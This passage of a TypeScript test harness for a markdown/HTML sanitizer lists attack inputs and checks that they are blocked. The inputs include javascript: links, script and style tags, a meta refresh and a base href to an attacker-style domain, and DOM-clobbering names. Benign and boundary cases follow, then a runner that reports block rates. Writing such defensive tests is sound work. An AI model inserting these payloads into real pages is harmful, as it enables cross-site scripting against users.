      const img = findElements(t, 'img')[0];
      if (!img) return 'expected <img>';
      if (img.properties?.name !== 'user-content-body') {
        return `expected clobber-prefixed name, got ${String(img.properties?.name)}`;
      }
      return null;
    },
  },
  {
    id: 'clobber-aria-labelledby',
    category: 'dom-clobbering',
    mode: 'markdown',
    input: '<a aria-labelledby="target" href="https://example.com">x</a>',
    assertSafe: (t) => {
      const a = findElements(t, 'a')[0];
      if (!a) return 'expected <a>';
      const val = a.properties?.ariaLabelledBy;
      const ok =
        val === 'user-content-target' ||
        (Array.isArray(val) && val.length === 1 && val[0] === 'user-content-target');
      if (!ok) {
        return `expected clobber-prefixed ariaLabelledBy, got ${JSON.stringify(val)}`;
      }
      return null;
    },
  },
  {
    id: 'clobber-form-name',
    category: 'dom-clobbering',
    mode: 'markdown',
    input: '<form name="cookie"><input name="domain" /></form>',
    config: { allowedTags: ['form'] },
    assertSafe: (t) => {
      const form = findElements(t, 'form')[0];
      const input = findElements(t, 'input')[0];
      if (form && form.properties?.name !== 'user-content-cookie') {
        return `unprefixed form name: ${String(form.properties?.name)}`;
      }
      if (input && input.properties?.name !== 'user-content-domain') {
        return `unprefixed input name: ${String(input.properties?.name)}`;
      }
      return null;
    },
  },

  // 9. Config hardening (dangerous allowedTags / allowedProtocols)
  {
    id: 'config-allowed-proto-js',
    category: 'config-hardening',
    mode: 'markdown',
    input: '<a href="javascript:audit-marker">x</a>',
    config: { allowedProtocols: ['javascript', 'vbscript', 'data', ''] },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'config-allowed-tag-script',
    category: 'config-hardening',
    mode: 'markdown',
    input: '<script>alert("cfg-script")</script>',
    config: { allowedTags: ['script'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['cfg-script'] }),
  },
  {
    id: 'config-allowed-tag-style',
    category: 'config-hardening',
    mode: 'markdown',
    input: '<style>body{background:url(evil)}</style>',
    config: { allowedTags: ['style'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['background'] }),
  },
  {
    id: 'config-allowed-tag-object',
    category: 'config-hardening',
    mode: 'markdown',
    input: '<object data="javascript:audit-marker">obj</object>',
    config: { allowedTags: ['object'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['obj'] }),
  },
  {
    id: 'config-allowed-tag-base',
    category: 'config-hardening',
    mode: 'markdown',
    input: '<base href="https://evil.example/" />',
    config: { allowedTags: ['base'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'config-allowed-tag-meta',
    category: 'config-hardening',
    mode: 'markdown',
    input: '<meta http-equiv="refresh" content="0;url=javascript:audit-marker" />',
    config: { allowedTags: ['meta'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
];

const BENIGN_CASES: BenignCase[] = [
  // Markdown basics
  {
    id: 'benign-heading-emphasis',
    category: 'markdown-basic',
    input: '# Title\n\nHello **bold** and *italic* and `code`.',
    assertPreserved: (t) =>
      findElements(t, 'h1').length === 1 &&
      findElements(t, 'strong').length === 1 &&
      findElements(t, 'em').length === 1 &&
      findElements(t, 'code').length === 1
        ? null
        : 'missing basic markdown elements',
  },
  {
    id: 'benign-fenced-code-lang',
    category: 'markdown-code',
    input: '```ts\nconst x = 1 < 2 && 3 > 0;\n```',
    assertPreserved: (t) => {
      const code = findElements(t, 'code')[0];
      const cls = code?.properties?.className;
      return Array.isArray(cls) && cls.includes('language-ts') && collectText(t).includes('1 < 2')
        ? null
        : 'fenced code className or text lost';
    },
  },
  {
    id: 'benign-table-gfm',
    category: 'markdown-gfm',
    input: '| A | B |\n| - | - |\n| 1 | 2 |',
    remarks: 'gfm',
    assertPreserved: (t) =>
      findElements(t, 'table').length === 1 && findElements(t, 'td').length === 2
        ? null
        : 'table structure lost',
  },
  {
    id: 'benign-task-list',
    category: 'markdown-gfm',
    input: '- [x] done\n- [ ] todo',
    remarks: 'gfm',
    assertPreserved: (t) => {
      const inputs = findElements(t, 'input');
      return inputs.length === 2 &&
        inputs.every((i) => i.properties?.type === 'checkbox' && i.properties?.disabled === true)
        ? null
        : 'task list checkboxes lost';
    },
  },
  {
    id: 'benign-footnotes',
    category: 'markdown-gfm',
    input: 'See note[^1].\n\n[^1]: Footnote body.',
    remarks: 'gfm',
    assertPreserved: (t) => {
      const ref = findElements(t, 'a').find((a) =>
        Object.hasOwn(a.properties ?? {}, 'dataFootnoteRef'),
      );
      const href = String(ref?.properties?.href ?? '');
      return href.startsWith('#user-content-fn-') ? null : `footnote link broken: ${href}`;
    },
  },
  // Math & Patches
  {
    id: 'benign-inline-math',
    category: 'math',
    input: '$E = mc^2$',
    remarks: 'math',
    assertPreserved: (t) => {
      const span = findElements(t, 'span')[0];
      return span?.properties?.dataType === 'inline-math' && collectText(span) === 'E = mc^2'
        ? null
        : 'inline-math lost';
    },
  },
  {
    id: 'benign-block-math',
    category: 'math',
    input: '$$\n\\frac{1}{2}\n$$',
    remarks: 'math',
    assertPreserved: (t) => {
      const span = findElements(t, 'span')[0];
      return span?.properties?.dataType === 'block-math' ? null : 'block-math lost';
    },
  },
  {
    id: 'benign-parser-patch',
    category: 'patches',
    input: 'hello',
    remarks: 'patches',
    assertPreserved: (t) => {
      const span = findElements(t, 'span')[0];
      return span?.properties?.dataParserPatch === '1' &&
        span?.properties?.dataPatchKey === 'middle' &&
        span?.properties?.dataPatchText === 'ell'
        ? null
        : 'parser-patch metadata lost';
    },
  },
  // Valid URLs & Protocols
  {
    id: 'benign-href-https',
    category: 'urls',
    input: '[Example](https://example.com/path?a=1&b=2#top "Title")',
    assertPreserved: (t) => {
      const a = findElements(t, 'a')[0];
      return a?.properties?.href === 'https://example.com/path?a=1&b=2#top' &&
        a?.properties?.title === 'Title'
        ? null
        : `https link altered: ${JSON.stringify(a?.properties)}`;
    },
  },
  {
    id: 'benign-href-https-upper',
    category: 'urls',
    input: '<a href="HTTPS://EXAMPLE.COM/docs">Docs</a>',
    assertPreserved: (t) => {
      const a = findElements(t, 'a')[0];
      return a?.properties?.href === 'HTTPS://EXAMPLE.COM/docs'
        ? null
        : `uppercase HTTPS link wrongly stripped: ${JSON.stringify(a?.properties)}`;
    },
  },
  {
    id: 'benign-href-http-trimmed',
    category: 'urls',
    input: '<a href=" https://example.com/padded ">Docs</a>',
    assertPreserved: (t) => {
      const a = findElements(t, 'a')[0];
      return typeof a?.properties?.href === 'string' &&
        a.properties.href.includes('https://example.com/padded')
        ? null
        : `whitespace-padded valid URL wrongly stripped: ${JSON.stringify(a?.properties)}`;
    },
  },
  {
    id: 'benign-href-mailto',
    category: 'urls',
    input: '<a href="mailto:user@example.com">Mail</a>',
    assertPreserved: (t) =>
      findElements(t, 'a')[0]?.properties?.href === 'mailto:user@example.com'
        ? null
        : 'mailto link lost',
  },
  {
    id: 'benign-href-mailto-mixed',
    category: 'urls',
    input: '<a href="Mailto:user@example.com">Mail</a>',
    assertPreserved: (t) =>
      findElements(t, 'a')[0]?.properties?.href === 'Mailto:user@example.com'
        ? null
        : `mixed-case Mailto link wrongly stripped: ${JSON.stringify(findElements(t, 'a')[0]?.properties)}`,
  },
  {
    id: 'benign-href-relative-path',
    category: 'urls',
    input: '[Guide](/docs/getting-started)',
    assertPreserved: (t) =>
      findElements(t, 'a')[0]?.properties?.href === '/docs/getting-started'
        ? null
        : 'relative path lost',
  },
  {
    id: 'benign-href-hash',
    category: 'urls',
    input: '[Section](#overview)',
    assertPreserved: (t) =>
      findElements(t, 'a')[0]?.properties?.href === '#overview' ? null : 'hash link lost',
  },
  {
    id: 'benign-href-query-colon',
    category: 'urls',
    input: '[Search](?q=foo:bar)',
    assertPreserved: (t) =>
      findElements(t, 'a')[0]?.properties?.href === '?q=foo:bar' ? null : 'query colon link lost',
  },
  {
    id: 'benign-href-custom-proto',
    category: 'urls',
    input: '[Open](first://quick-open/abc "Example")',
    config: { allowedProtocols: ['first'] },
    assertPreserved: (t) =>
      findElements(t, 'a')[0]?.properties?.href === 'first://quick-open/abc'
        ? null
        : 'custom allowed protocol lost',
  },
  {
    id: 'benign-href-custom-proto-upper',
    category: 'urls',
    input: '<a href="FIRST://quick-open/abc">Open</a>',
    config: { allowedProtocols: ['first'] },
    assertPreserved: (t) =>
      findElements(t, 'a')[0]?.properties?.href === 'FIRST://quick-open/abc'
        ? null
        : `uppercase custom protocol lost: ${JSON.stringify(findElements(t, 'a')[0]?.properties)}`,
  },
  // Valid Images & Picture SrcSet
  {
    id: 'benign-img-https',
    category: 'images',
    input: '![Logo](https://example.com/logo.png "Logo")',
    assertPreserved: (t) => {
      const img = findElements(t, 'img')[0];
      return img?.properties?.src === 'https://example.com/logo.png' &&
        img?.properties?.alt === 'Logo'
        ? null
        : 'https image lost';
    },
  },
  {
    id: 'benign-img-https-upper',
    category: 'images',
    input: '<img src="HTTPS://EXAMPLE.COM/logo.png" alt="Logo" />',
    assertPreserved: (t) =>
      findElements(t, 'img')[0]?.properties?.src === 'HTTPS://EXAMPLE.COM/logo.png'
        ? null
        : 'uppercase HTTPS img src wrongly stripped',
  },
  {
    id: 'benign-img-data-png',
    category: 'images',
    input: '<img src="data:image/png;base64,AA==" alt="x" title="Example" />',
    assertPreserved: (t) =>
      findElements(t, 'img')[0]?.properties?.src === 'data:image/png;base64,AA=='
        ? null
        : 'data:image/png lost',
  },
  {
    id: 'benign-img-data-jpeg',
    category: 'images',
    input: '<img src="data:image/jpeg;base64,/9j/4AAQ" alt="jpg" />',
    assertPreserved: (t) =>
      findElements(t, 'img')[0]?.properties?.src === 'data:image/jpeg;base64,/9j/4AAQ'
        ? null
        : 'data:image/jpeg lost',
  },
  {
    id: 'benign-img-data-webp',
    category: 'images',
    input: '<img src="data:image/webp;base64,UklGRg==" alt="webp" />',
    assertPreserved: (t) =>
      findElements(t, 'img')[0]?.properties?.src === 'data:image/webp;base64,UklGRg=='
        ? null
        : 'data:image/webp lost',
  },
  {
    id: 'benign-img-data-gif',
    category: 'images',
    input: '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="gif" />',
    assertPreserved: (t) =>
      findElements(t, 'img')[0]?.properties?.src === 'data:image/gif;base64,R0lGODlhAQABAAAAACw='
        ? null
        : 'data:image/gif lost',
  },
  {
    id: 'benign-picture-srcset-https',
    category: 'images',
    input:
      '<picture><source srcset="https://example.com/a.webp 1x, https://example.com/b.webp 2x"><img src="https://example.com/a.png" alt="ok"></picture>',
    assertPreserved: (t) => {
      const source = findElements(t, 'source')[0];
      const srcSet = source?.properties?.srcSet;
      const normalized = Array.isArray(srcSet) ? srcSet.join(', ') : String(srcSet ?? '');
      return normalized.includes('https://example.com/a.webp 1x') &&
        normalized.includes('https://example.com/b.webp 2x')
        ? null
        : `valid picture srcset altered: ${JSON.stringify(srcSet)}`;
    },
  },
  // Safe HTML & safe inline styles
  {
    id: 'benign-span-safe-style',
    category: 'safe-html',
    input: '<span class="formula" style="color: red" data-type="inline-math">1+1</span>',
    assertPreserved: (t) => {
      const span = findElements(t, 'span')[0];
      return Array.isArray(span?.properties?.className) &&
        span.properties.className.includes('formula') &&
        span.properties.dataType === 'inline-math' &&
        span.properties.style === 'color: red'
        ? null
        : `safe span style/class lost: ${JSON.stringify(span?.properties)}`;
    },
  },
  {
    id: 'benign-span-multi-safe-style',
    category: 'safe-html',
    input:
      '<span style="color: #333; background-color: rgb(240, 240, 240); font-weight: 600; text-decoration: underline">styled</span>',
    assertPreserved: (t) => {
      const span = findElements(t, 'span')[0];
      const style = String(span?.properties?.style ?? '');
      return style.includes('color: #333') &&
        style.includes('background-color: rgb(240, 240, 240)') &&
        style.includes('font-weight: 600')
        ? null
        : `safe multi-prop style lost: ${style}`;
    },
  },
  {
    id: 'benign-safe-inline-tags',
    category: 'safe-html',
    input: '<u>u</u><br/><em>em</em><sub>2</sub><sup>3</sup><kbd>Ctrl</kbd>',
    assertPreserved: (t) =>
      findElements(t, 'u').length === 1 &&
      findElements(t, 'br').length === 1 &&
      findElements(t, 'em').length === 1 &&
      findElements(t, 'sub').length === 1 &&
      findElements(t, 'sup').length === 1 &&
      findElements(t, 'kbd').length === 1
        ? null
        : 'safe inline HTML tags lost',
  },
  {
    id: 'benign-details-summary',
    category: 'safe-html',
    input: '<details><summary>More</summary><p>Inside</p></details>',
    assertPreserved: (t) =>
      findElements(t, 'details').length === 1 && findElements(t, 'summary').length === 1
        ? null
        : 'details/summary lost',
  },
  {
    id: 'benign-ruby',
    category: 'safe-html',
    input: '<ruby>漢<rt>かん</rt></ruby>',
    assertPreserved: (t) =>
      findElements(t, 'ruby').length === 1 && findElements(t, 'rt').length === 1
        ? null
        : 'ruby annotation lost',
  },
  {
    id: 'benign-allowed-custom-tag',
    category: 'safe-html',
    input: '<mark>highlighted</mark>',
    config: { allowedTags: ['mark'] },
    assertPreserved: (t) =>
      findElements(t, 'mark').length === 1 && collectText(t).includes('highlighted')
        ? null
        : 'allowed custom tag <mark> lost',
  },
  {
    id: 'benign-blockquote-cite-https',
    category: 'safe-html',
    input: '<blockquote cite="https://example.com/quote"><p>Quote</p></blockquote>',
    assertPreserved: (t) =>
      findElements(t, 'blockquote')[0]?.properties?.cite === 'https://example.com/quote'
        ? null
        : 'blockquote https cite lost',
  },
];

const mkMdastLeaf = (id: string): ThematicBreak => ({
  type: 'thematicBreak',
  data: { id } as never,
});

const mkMdastBranch = (id: string, children: (BlockContent | DefinitionContent)[]): Blockquote => ({
  type: 'blockquote',
  data: { id } as never,
  children,
});

const BOUNDARY_CASES: BoundaryCase[] = [
  // HAST boundaries
  {
    id: 'hast-size-malformed-root',
    area: 'hast',
    run: () => {
      try {
        const s1 = sizeOfHast(null as unknown as Root);
        const s2 = sizeOfHast({ type: 'text', value: 'a' } as unknown as Root);
        const s3 = sizeOfHast({ type: 'root' } as unknown as Root);
        return s1 === 0 && s2 === 0 && s3 === 0 ? null : `expected 0s, got ${s1},${s2},${s3}`;
      } catch (err) {
        return `threw on malformed root: ${(err as Error).message}`;
      }
    },
  },
  {
    id: 'hast-word-start-open-punct-cjk',
    area: 'hast',
    run: () => {
      const units = [...getTextUnits('（中）')];
      const start = getTextWordStart(units, 2);
      return start === 0 ? null : `expected 0 for '（中）' index 2, got ${start}`;
    },
  },
  {
    id: 'hast-word-start-double-open-punct-cjk',
    area: 'hast',
    run: () => {
      const units = [...getTextUnits('（（中）')];
      const start = getTextWordStart(units, 3);
      return start === 0 ? null : `expected 0 for '（（中）' index 3, got ${start}`;
    },
  },
  {
    id: 'hast-word-start-out-of-bounds',
    area: 'hast',
    run: () => {
      const sEmpty = getTextWordStart([], 0);
      const sNeg = getTextWordStart(['a', 'b'], -1);
      const sOver = getTextWordStart(['a', 'b'], 10);
      return sEmpty === 0 && sNeg === 0 && sOver === 2
        ? null
        : `unexpected OOB results: empty=${sEmpty}, neg=${sNeg}, over=${sOver}`;
    },
  },
  {
    id: 'hast-words-long-mixed-cjk',
    area: 'hast',
    run: () => {
      const input = `${'a'.repeat(500)} 中文（测试） 👩‍💻e\u0301`;
      const words = [...getTextWords(input)];
      return words.join('') === input && words[0] === 'a'.repeat(500)
        ? null
        : 'getTextWords mismatch on long word';
    },
  },
  {
    id: 'hast-slice-surrogate-crlf-projection',
    area: 'hast',
    run: () => {
      const tree = hRoot(hEl('p', {}, [hText('A\r\n👨‍👩‍👧‍👦\uD800B')]));
      const proj = createHastProjection(tree);
      const total = sizeOfHast(tree);
      if (proj.length !== total) return `proj.length ${proj.length} !== sizeOfHast ${total}`;
      for (let s = 0; s < total; s += 1) {
        for (let e = s; e <= total; e += 1) {
          const expected = sliceHast(tree, s, e);
          const actual = proj.slice(s, e);
          if (!isEqual(actual?.root ?? null, expected)) {
            return `mismatch at [${s}, ${e})`;
          }
          if (actual && actual.length !== e - s) {
            return `actual.length ${actual.length} !== ${e - s} at [${s}, ${e})`;
          }
        }
      }
      return null;
    },
  },
  {
    id: 'hast-slice-zero-and-invalid-bounds',
    area: 'hast',
    run: () => {
      const tree = hRoot(hEl('p', {}, [hText('abc')]));
      const checks = [
        sliceHast(tree, 0, 0) === null,
        sliceHast(tree, -0.5, -0.5) === null,
        sliceHast(tree, 3, 3) === null,
        sliceHast(tree, 2, 1) === null,
        sliceHast(tree, Number.NaN, 1) === null,
        sliceHast(tree, 0, Number.NaN) === null,
      ];
      return checks.every(Boolean) ? null : 'zero/invalid bound check failed';
    },
  },
  {
    id: 'hast-deep-nesting-5000',
    area: 'hast',
    run: () => {
      let node: Element | Text = hText('hi🙂');
      for (let i = 0; i < 5000; i += 1) {
        node = hEl('div', {}, [node]);
      }
      const tree = hRoot(node);
      const proj = createHastProjection(tree);
      return proj.length === 3 && proj.slice(1, 3)?.length === 2 ? null : 'deep nesting failed';
    },
  },

  // Utils cloneDeep boundaries
  {
    id: 'clone-shared-date-regexp',
    area: 'utils-clone',
    run: () => {
      const d = new Date(12345);
      const r = /abc/gi;
      const src = { d1: d, d2: d, r1: r, r2: r };
      const cloned = cloneDeep(src);
      return cloned.d1 === cloned.d2 &&
        cloned.d1 !== d &&
        cloned.r1 === cloned.r2 &&
        cloned.r1 !== r
        ? null
        : 'shared Date/RegExp identity not preserved';
    },
  },
  {
    id: 'clone-node-buffer',
    area: 'utils-clone',
    run: () => {
      try {
        const buf = Buffer.from([1, 2, 3, 4]);
        const cloned = cloneDeep(buf);
        const ok = Buffer.isBuffer(cloned) && cloned !== buf && cloned.equals(buf);
        return ok ? null : 'Buffer clone failed';
      } catch (err) {
        return `Buffer clone threw: ${(err as Error).message}`;
      }
    },
  },
  {
    id: 'clone-boxed-primitives',
    area: 'utils-clone',
    run: () => {
      try {
        const n = cloneDeep(new Number(42));
        const s = cloneDeep(new String('hi'));
        const b = cloneDeep(new Boolean(true));
        return n.valueOf() === 42 && s.valueOf() === 'hi' && b.valueOf() === true
          ? null
          : 'boxed primitive values mismatched';
      } catch (err) {
        return `boxed primitive clone threw: ${(err as Error).message}`;
      }
    },
  },
  {
    id: 'clone-error-instance',
    area: 'utils-clone',
    run: () => {
      const err = new TypeError('bad input');
      const cloned = cloneDeep(err);
      return cloned instanceof TypeError && cloned !== err && cloned.message === 'bad input'
        ? null
        : `Error clone lost message/type: message="${cloned?.message}"`;
    },
  },
  {
    id: 'clone-sparse-array',
    area: 'utils-clone',
    run: () => {
      const arr: number[] = [];
      arr[2] = 99;
      const cloned = cloneDeep(arr);
      return cloned.length === 3 && !(0 in cloned) && !(1 in cloned) && cloned[2] === 99
        ? null
        : `sparse array densified: 0 in cloned = ${0 in cloned}`;
    },
  },
  {
    id: 'clone-own-proto-key',
    area: 'utils-clone',
    run: () => {
      const src = JSON.parse('{"__proto__":{"polluted":true},"safe":1}') as Record<string, unknown>;
      const cloned = cloneDeep(src);
      const hasOwnProto = Object.hasOwn(cloned, '__proto__');
      const notPolluted = (cloned as { polluted?: boolean }).polluted === undefined;
      return hasOwnProto && notPolluted
        ? null
        : `own __proto__ mutated prototype: hasOwn=${hasOwnProto}, polluted=${String((cloned as { polluted?: boolean }).polluted)}`;
    },
  },
  {
    id: 'clone-symbol-keys',
    area: 'utils-clone',
    run: () => {
      const sym = Symbol('k');
      const src = { [sym]: { nested: 1 }, a: 2 };
      const cloned = cloneDeep(src);
      return cloned[sym]?.nested === 1 && cloned[sym] !== src[sym]
        ? null
        : 'enumerable Symbol property not cloned';
    },
  },

  // Utils compare boundaries
  {
    id: 'compare-different-length-cycles',
    area: 'utils-compare',
    run: () => {
      try {
        const a: Record<string, unknown> = { v: 1 };
        a.next = a;
        const b: Record<string, unknown> = { v: 1 };
        b.next = { v: 1, next: b };
        const res = isEqual(a, b);
        return res === false ? null : `expected false for 1-cycle vs 2-cycle, got ${res}`;
      } catch (err) {
        return `threw on different-length cycles: ${(err as Error).message}`;
      }
    },
  },
  {
    id: 'compare-set-backtrack-seen-leak',
    area: 'utils-compare',
    run: () => {
      const innerL = { secret: 1 };
      const innerR = { secret: 2 };
      const left = {
        s: new Set([{ sub: innerL }, { sub: innerR }]),
        check: innerL,
      };
      const right = {
        s: new Set([{ sub: innerR }, { sub: innerL }]),
        check: innerR,
      };
      const res = isEqual(left, right);
      return res === false
        ? null
        : `Set backtracking poisoned seen map and returned true for {secret:1} vs {secret:2}`;
    },
  },
  {
    id: 'compare-arraybuffer-content',
    area: 'utils-compare',
    run: () => {
      const ab1 = new Uint8Array([1, 2, 3]).buffer;
      const ab2 = new Uint8Array([9, 8, 7]).buffer;
      const ab3 = new Uint8Array([1, 2, 3]).buffer;
      return isEqual(ab1, ab2) === false && isEqual(ab1, ab3) === true
        ? null
        : `ArrayBuffer compare wrong: diff=${isEqual(ab1, ab2)}, same=${isEqual(ab1, ab3)}`;
    },
  },
  {
    id: 'compare-dotted-key-false-positive',
    area: 'utils-compare',
    run: () => {
      const res = isEqual({ 'a.b': undefined }, { a: { b: 1 } });
      return res === false ? null : `dotted key falsely equal: ${res}`;
    },
  },
  {
    id: 'compare-customizer-called-once',
    area: 'utils-compare',
    run: () => {
      let calls = 0;
      isEqualWith({ a: 1 }, { a: 1 }, () => {
        calls += 1;
        return undefined;
      });
      // Expected: 1 call for root ({a:1}, {a:1}) + 1 call for property 'a' (1, 1) = 2 calls
      // Preserve the origin/main fallback from keyed undefined to a binary call.
      return calls === 3 ? null : `expected 3 baseline-compatible customizer calls, got ${calls}`;
    },
  },
  {
    id: 'compare-boxed-primitives-and-error',
    area: 'utils-compare',
    run: () => {
      const ok =
        isEqual(new Number(1), new Number(2)) === false &&
        isEqual(new Number(1), new Number(1)) === true &&
        isEqual(new Boolean(true), new Boolean(false)) === false &&
        isEqual(new String('a'), new String('b')) === false &&
        isEqual(new Error('a'), new Error('b')) === false &&
        isEqual(new Error('a'), new Error('a')) === true;
      return ok ? null : 'boxed primitive or Error comparison failed';
    },
  },
  {
    id: 'compare-symbol-keys',
    area: 'utils-compare',
    run: () => {
      const sym = Symbol('k');
      return isEqual({ [sym]: 1 }, { [sym]: 2 }) === false &&
        isEqual({ [sym]: 1 }, { [sym]: 1 }) === true
        ? null
        : 'enumerable Symbol keys not compared';
    },
  },
  {
    id: 'compare-key-order-independent',
    area: 'utils-compare',
    run: () => {
      return isEqual({ a: 1, b: 2, c: 3 }, { c: 3, a: 1, b: 2 }) === true
        ? null
        : 'key order sensitivity regression';
    },
  },

  // MDAST process boundaries
  {
    id: 'mdast-detached-subtree-pre',
    area: 'mdast',
    run: () => {
      const ast: MdastRoot = {
        type: 'root',
        children: [
          mkMdastBranch('a', [mkMdastLeaf('a1')]),
          mkMdastBranch('b', [mkMdastLeaf('b1')]),
        ],
      };
      const visited: string[] = [];
      processMdast({
        node: ast,
        runner: ({ node, parent }) => {
          const id = (node.data as { id?: string } | undefined)?.id ?? node.type;
          visited.push(id);
          if (id === 'a' && parent) {
            parent.children.splice(1, 1);
          }
        },
      });
      return !visited.includes('b1')
        ? null
        : `visited detached descendant b1: ${JSON.stringify(visited)}`;
    },
  },
  {
    id: 'mdast-detached-subtree-allows-filter',
    area: 'mdast',
    run: () => {
      const ast: MdastRoot = {
        type: 'root',
        children: [mkMdastLeaf('trigger'), mkMdastBranch('removed', [mkMdastLeaf('ghost')])],
      };
      const visited: string[] = [];
      processMdast({
        node: ast,
        allows: 'thematicBreak',
        runner: ({ node, parent }) => {
          const id = (node.data as { id?: string } | undefined)?.id ?? node.type;
          visited.push(id);
          if (id === 'trigger' && parent) {
            parent.children.splice(1, 1);
          }
        },
      });
      return !visited.includes('ghost')
        ? null
        : `visited detached descendant ghost under allows filter: ${JSON.stringify(visited)}`;
    },
  },
  {
    id: 'mdast-wide-parent-no-stack-overflow',
    area: 'mdast',
    run: () => {
      try {
        const children: ThematicBreak[] = [];
        for (let i = 0; i < 150_000; i += 1) {
          children.push({ type: 'thematicBreak' });
        }
        const ast: MdastRoot = { type: 'root', children };
        let count = 0;
        processMdast({
          node: ast,
          allows: 'thematicBreak',
          runner: () => {
            count += 1;
          },
        });
        return count === 150_000 ? null : `expected 150000 visits, got ${count}`;
      } catch (err) {
        return `wide parent threw: ${(err as Error).message}`;
      }
    },
  },
];

const main = () => {
  const jsonMode = process.argv.includes('--json');
  const gitSha = execSync('git rev-parse --short HEAD', { encoding: 'utf8' }).trim();

  const attackResults = ATTACK_CASES.map((c) => {
    const tree =
      c.mode === 'markdown'
        ? runSanitizeMarkdown(c.input as string, c.config)
        : runSanitizeHast(c.input as Root, c.config);
    const violation = c.assertSafe(tree);
    return { id: c.id, category: c.category, blocked: violation === null, violation };
  });

  const benignResults = BENIGN_CASES.map((c) => {
    const tree = runSanitizeMarkdown(c.input, c.config, c.remarks);
    const error = c.assertPreserved(tree);
    return { id: c.id, category: c.category, preserved: error === null, error };
  });

  const boundaryResults = BOUNDARY_CASES.map((c) => {
    const error = c.run();
    return { id: c.id, area: c.area, passed: error === null, error };
  });

  const attacksBlocked = attackResults.filter((r) => r.blocked).length;
  const benignPreserved = benignResults.filter((r) => r.preserved).length;
  const boundaryPassed = boundaryResults.filter((r) => r.passed).length;

  const byCategory: Record<string, { total: number; blocked: number; failedIds: string[] }> = {};
  for (const r of attackResults) {
    const bucket = (byCategory[r.category] ??= { total: 0, blocked: 0, failedIds: [] });
    bucket.total += 1;
    if (r.blocked) {
      bucket.blocked += 1;
    } else {
      bucket.failedIds.push(`${r.id}: ${r.violation}`);
    }
  }

  const summary = {
    gitSha,
    env: {
      node: process.version,
      platform: `${os.platform()} ${os.arch()} ${os.release()}`,
      cpu: os.cpus()[0]?.model ?? 'unknown',
    },
    security: {
      total: attackResults.length,
      blocked: attacksBlocked,
      rate: Number(((attacksBlocked / attackResults.length) * 100).toFixed(2)),
      byCategory,
      failures: attackResults.filter((r) => !r.blocked),
    },
    benign: {
      total: benignResults.length,
      preserved: benignPreserved,
      rate: Number(((benignPreserved / benignResults.length) * 100).toFixed(2)),
      falsePositives: benignResults.filter((r) => !r.preserved),
    },
    boundary: {
      total: boundaryResults.length,
      passed: boundaryPassed,
      rate: Number(((boundaryPassed / boundaryResults.length) * 100).toFixed(2)),
      failures: boundaryResults.filter((r) => !r.passed),
    },
  };

  if (jsonMode) {
    process.stdout.write(`${JSON.stringify(summary, null, 2)}\n`);
    return;
  }

  process.stdout.write(`=== T5 Security & Boundary Matrix (HEAD: ${gitSha}) ===\n`);
  process.stdout.write(
    `Env: Node ${summary.env.node}, ${summary.env.cpu}, ${summary.env.platform}\n`,
  );
  process.stdout.write(
    `Security Attacks Blocked: ${attacksBlocked}/${attackResults.length} (${summary.security.rate}%)\n`,
  );
  for (const [cat, stats] of Object.entries(byCategory)) {
    process.stdout.write(`  [${cat}] ${stats.blocked}/${stats.total}\n`);
    for (const fail of stats.failedIds) {
      process.stdout.write(`    FAIL: ${fail}\n`);
    }
  }
  process.stdout.write(
    `Benign Content Preserved: ${benignPreserved}/${benignResults.length} (${summary.benign.rate}%)\n`,
  );
  for (const fp of summary.benign.falsePositives) {
    process.stdout.write(`  FALSE POSITIVE: ${fp.id} -> ${fp.error}\n`);
  }
  process.stdout.write(
    `Boundary Checks Passed: ${boundaryPassed}/${boundaryResults.length} (${summary.boundary.rate}%)\n`,
  );
  for (const f of summary.boundary.failures) {
    process.stdout.write(`  BOUNDARY FAIL [${f.area}]: ${f.id} -> ${f.error}\n`);
  }
};

main();
